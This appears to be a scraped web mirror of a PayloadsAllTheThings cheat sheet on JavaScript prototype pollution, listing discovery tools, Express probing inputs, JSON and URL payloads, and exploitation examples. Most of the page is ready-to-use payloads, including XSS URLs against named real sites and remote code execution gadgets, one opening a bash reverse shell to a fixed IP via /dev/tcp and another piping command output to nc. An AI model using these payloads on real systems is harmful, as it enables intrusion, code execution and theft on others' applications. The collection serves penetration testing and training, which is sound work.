# Prototype Pollution

Source page: https://hexbrainai.com/payloads/Prototype%20Pollution

## Overview

> Prototype pollution is a type of vulnerability that occurs in JavaScript when properties of Object.prototype are modified. This is particularly risky because JavaScript objects are dynamic and we can add properties to them at any time. Also, almost all objects in JavaScript inherit from Object.prototype, making it a potential attack vector.

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Prototype%20Pollution/README.md#prototype-pollution

## Tools

- yeswehack/pp-finder - Help you find gadget for prototype pollution exploitation
- yuske/silent-spring - Prototype Pollution Leads to Remote Code Execution in Node.js
- yuske/server-side-prototype-pollution - Server-Side Prototype Pollution gadgets in Node.js core code and 3rd party NPM packages
- BlackFan/client-side-prototype-pollution - Prototype Pollution and useful Script Gadgets
- portswigger/server-side-prototype-pollution - Burp Suite Extension detectiong Prototype Pollution vulnerabilities
- msrkp/PPScan - Client Side Prototype Pollution Scanner

Sources:
- https://github.com/yeswehack/pp-finder
- https://github.com/yuske/silent-spring
- https://github.com/yuske/server-side-prototype-pollution
- https://github.com/BlackFan/client-side-prototype-pollution
- https://github.com/portswigger/server-side-prototype-pollution
- https://github.com/msrkp/PPScan
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Prototype%20Pollution/README.md#tools

## Methodology

In JavaScript, prototypes are what allow objects to inherit features from other objects. If an attacker is able to add or modify properties of
Object.prototype
, they can essentially affect all objects that inherit from that prototype, potentially leading to various kinds of security risks.

javascript
Copy

```
var myDog = new Dog();
```

javascript
2 lines
Copy

```
// Points to the function "Dog"
myDog.constructor;
```

javascript
4 lines
Copy

```
// Points to the class definition of "Dog"
myDog.constructor.prototype;
myDog.__proto__;
myDog["__proto__"];
```

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Prototype%20Pollution/README.md#methodology

## Methodology > Examples

- Imagine that an application uses an object to maintain configuration settings, like this: javascript 3 lines Copy 1 2 3 let config = { isAdmin : false };
- An attacker might be able to add an isAdmin property to Object.prototype , like this: javascript Copy Object . prototype . isAdmin = true ;

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Prototype%20Pollution/README.md#examples

## Methodology > Manual Testing

- ExpressJS: { "__proto__":{"parameterLimit":1}} + 2 parameters in GET request, at least 1 must be reflected in the response.
- ExpressJS: { "__proto__":{"ignoreQueryPrefix":true}} + ??foo=bar
- ExpressJS: { "__proto__":{"allowDots":true}} + ?foo.bar=baz
- Change the padding of a JSON response: { "__proto__":{"json spaces":" "}} + {"foo":"bar"} , the server should return {"foo": "bar"}
- Modify CORS header responses: { "__proto__":{"exposedHeaders":["foo"]}} , the server should return the header Access-Control-Expose-Headers .
- Change the status code: { "__proto__":{"status":510}}

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Prototype%20Pollution/README.md#manual-testing

## Methodology > Prototype Pollution via JSON Input

You can access the prototype of any object via the magic property
__proto__
.
The
JSON.parse()
function in JavaScript is used to parse a JSON string and convert it into a JavaScript object. Typically it is a sink function where prototype pollution can happen.

javascript
5 lines
Copy

```
{
    "__proto__": {
        "evilProperty": "evilPayload"
    }
}
```

Asynchronous payload for NodeJS.

javascript
7 lines
Copy

```
{
  "__proto__": {
    "argv0":"node",
    "shell":"node",
    "NODE_OPTIONS":"--inspect=payload\"\".oastify\"\".com"
  }
}
```

Polluting the prototype via the
constructor
property instead.

javascript
8 lines
Copy

```
{
    "constructor": {
        "prototype": {
            "foo": "bar",
            "json spaces": 10
        }
    }
}
```

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Prototype%20Pollution/README.md#prototype-pollution-via-json-input

## Methodology > Prototype Pollution in URL

Example of Prototype Pollution payloads found in the wild.

ps1
5 lines
Copy

```
https://victim.com/#a=b&__proto__[admin]=1
https://example.com/#__proto__[xxx]=alert(1)
http://server/servicedesk/customer/user/signup?__proto__.preventDefault.__proto__.handleObj.__proto__.delegateTarget=%3Cimg/src/onerror=alert(1)%3E
https://www.apple.com/shop/buy-watch/apple-watch?__proto__[src]=image&__proto__[onerror]=alert(1)
https://www.apple.com/shop/buy-watch/apple-watch?a[constructor][prototype]=image&a[constructor][prototype][onerror]=alert(1)
```

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Prototype%20Pollution/README.md#prototype-pollution-in-url

## Methodology > Prototype Pollution Exploitation

Depending if the prototype pollution is executed client (CSPP) or server side (SSPP), the impact will vary.

- Remote Command Execution: RCE in Kibana (CVE-2019-7609) javascript 2 lines Copy 1 2 . es (*). props (label. __proto__ . env . AAAA = 'require("child_process").exec("bash -i >& /dev/tcp/192.168.0.136/12345 0>&1");process.exit()//' ) . props (label. __proto__ . env . NODE_OPTIONS = '--require /proc/self/environ' )
- Remote Command Execution: RCE using EJS gadgets javascript 6 lines Copy 1 2 3 4 5 6 { "__proto__" : { "client" : 1 , "escapeFunction" : "JSON.stringify; process.mainModule.require('child_process').exec('id | nc localhost 4444')" } }
- Reflected XSS: Reflected XSS on www.hackerone.com via Wistia embed code - #986386
- Client-side bypass: Prototype pollution – and bypassing client-side HTML sanitizers
- Denial of Service

Sources:
- https://web.archive.org/web/20191031042307/https://research.securitum.com/prototype-pollution-rce-kibana-cve-2019-7609/
- https://web.archive.org/web/20230309172121/https://mizu.re/post/ejs-server-side-prototype-pollution-gadgets-to-rce
- https://web.archive.org/web/20200928082422/https://hackerone.com/reports/986386
- https://web.archive.org/web/20200908002825/https://research.securitum.com/prototype-pollution-and-bypassing-client-side-html-sanitizers/
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Prototype%20Pollution/README.md#prototype-pollution-exploitation

## Methodology > Prototype Pollution Payloads

javascript
11 lines
Copy

```
Object.__proto__["evilProperty"]="evilPayload"
Object.__proto__.evilProperty="evilPayload"
Object.constructor.prototype.evilProperty="evilPayload"
Object.constructor["prototype"]["evilProperty"]="evilPayload"
{"__proto__": {"evilProperty": "evilPayload"}}
{"__proto__.name":"test"}
x[__proto__][abaeead] = abaeead
x.__proto__.edcbcab = edcbcab
__proto__[eedffcb] = eedffcb
__proto__.baaebfc = baaebfc
?__proto__[test]=test
```

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Prototype%20Pollution/README.md#prototype-pollution-payloads

## Methodology > Prototype Pollution Gadgets

A "gadget" in the context of vulnerabilities typically refers to a piece of code or functionality that can be exploited or leveraged during an attack. When we talk about a "prototype pollution gadget," we're referring to a specific code path, function, or feature of an application that is susceptible to or can be exploited through a prototype pollution attack.

Either create your own gadget using part of the source with
yeswehack/pp-finder
, or try to use already discovered gadgets
yuske/server-side-prototype-pollution
/
BlackFan/client-side-prototype-pollution
.

Sources:
- https://github.com/yeswehack/pp-finder
- https://github.com/yuske/server-side-prototype-pollution
- https://github.com/BlackFan/client-side-prototype-pollution
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Prototype%20Pollution/README.md#prototype-pollution-gadgets
